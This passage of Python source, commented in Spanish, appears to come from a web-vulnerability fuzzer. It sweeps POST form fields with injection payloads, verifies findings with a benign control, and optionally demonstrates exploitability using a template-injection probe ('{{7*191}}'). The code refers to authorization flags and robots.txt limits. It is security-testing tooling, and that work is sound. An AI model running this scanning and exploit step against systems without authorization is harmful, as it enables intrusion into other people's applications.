    # para que se vea que se descartaron y por que.
    # Los formularios se barren ANTES de corroborar: un
    # hallazgo que llegue despues no pasaria por el control
    # negativo y entraria al informe sin veredicto, que es
    # justo lo que la regla dura del proyecto prohibe.
    # ---- formularios POST: la bateria COMPLETA, campo por campo ----
    # Antes esto probaba UN campo con UN payload de XSS. Contra el
    # laboratorio propio no se notaba, porque sus vulnerabilidades son
    # alcanzables por GET; contra OWASP PyGoat, donde 43 de las 46
    # entradas son `request.POST`, el barrido daba 0 hallazgos con
    # 12.560 peticiones. No estaba auditando la aplicacion: estaba
    # auditando su puerta.
    _say(f"probando {len(forms)} formulario(s) por POST...")
    for fm in forms:
        if fm["method"] != "post" or not fm["fields"]:
            continue
        base_post = ""
        _vals = fm.get("values") or {}
        r0 = ctx.post(fm["action"],
                      data={x: _vals.get(x, "1") for x in fm["fields"]})
        if r0 is not None:
            base_post = r0.text or ""
        for fld in fm["fields"]:
            # El token anti-CSRF no es un parametro de la aplicacion:
            # inyectarlo solo consigue que el servidor rechace la
            # peticion entera, y de paso enmascara los demas campos.
            if fld.lower() in _CAMPOS_TECNICOS:
                continue
            rep.params_tested += 1
            f = _test_param(ctx, fm["action"], fld, base_post, form=fm)
            if f is None:
                continue
            key = (urlparse(fm["action"]).path, fld, f.vuln)
            if key in seen_vuln:
                continue
            seen_vuln.add(key)
            f.technique = f"post/{f.technique}"
            f.form = fm
            rep.findings.append(f)


    if verify_findings and rep.findings:
        _say(f"verificando {len(rep.findings)} hallazgos "
             f"({verify_reps} repeticiones + control benigno)...")
        veredictos = []
        for f in rep.findings:
            ep_key = f.url.split("?")[0]
            base_text, natural = _ep_base.get(ep_key, ("", 0))
            try:
                v = verify_finding(ctx, f, base_text, natural, verify_reps)
            except Exception as e:
                rep.errors.append(f"verificando {f.url} {f.param}: {e}")
                continue
            veredictos.append(v)
            _say(f"  {v.status}: {f.vuln} en '{f.param}'")
        rep.verdicts = verify.summarize(veredictos)
        descartados = rep.verdicts.get(verify.REFUTED, 0)
        if descartados:
            _say(f"verificacion: {descartados} hallazgo(s) refutado(s) "
                 f"por el control negativo o por no reproducirse")

        # Un escalon mas que corroborar: DEMOSTRAR. Se manda una carga
        # cuyo resultado esperado NO viaja en ella (mandar `{{7*191}}`
        # y exigir `1337`), asi que verlo de vuelta no puede ser
        # reflexion. Solo sobre lo ya reportable, porque cuesta
        # peticiones, y nunca durante el barrido.
        if exploit_check:
            _say("demostrando explotabilidad de lo corroborado...")

            def _enviar(url, param, payload):
                return ctx.get(url, params={param: payload})

            rep.exploits = exploitability.confirm_findings(
                rep.findings, _enviar,
                lambda r: getattr(r, "text", "") or "",
                progress=_say)
            probados = rep.exploits.get(exploitability.EXPLOITABLE, 0)
            if probados:
                _say(f"demostracion: {probados} hallazgo(s) rindieron "
                     f"algo que el payload no contenia")

    rep.requests_sent = ctx.req
    rep.requests_skipped = ctx.skipped
    extra = (f", {ctx.skipped} omitidos por robots.txt"
             if ctx.skipped else "")
    _say(f"fuzzing completo: {len(rep.findings)} hallazgos, "
         f"{ctx.req} requests{extra}")
    return rep


if __name__ == "__main__":
    import json
    import sys
    tgt = target_policy.cli_target(sys.argv, what="el fuzzer")
    rep = run_fuzzer(tgt, progress_cb=lambda m: print(f"[fuzz] {m}"),
                     authorized="--authorized" in sys.argv[1:])
    d = rep.to_dict()
    print(json.dumps({
        "pages": d["pages_crawled"], "params": d["params_tested"],
        "requests": d["requests_sent"],
        "findings": [f"{f['vuln']} @ {f['param']} ({f['technique']})"
                     for f in d["findings"]],
    }, indent=2, ensure_ascii=False))
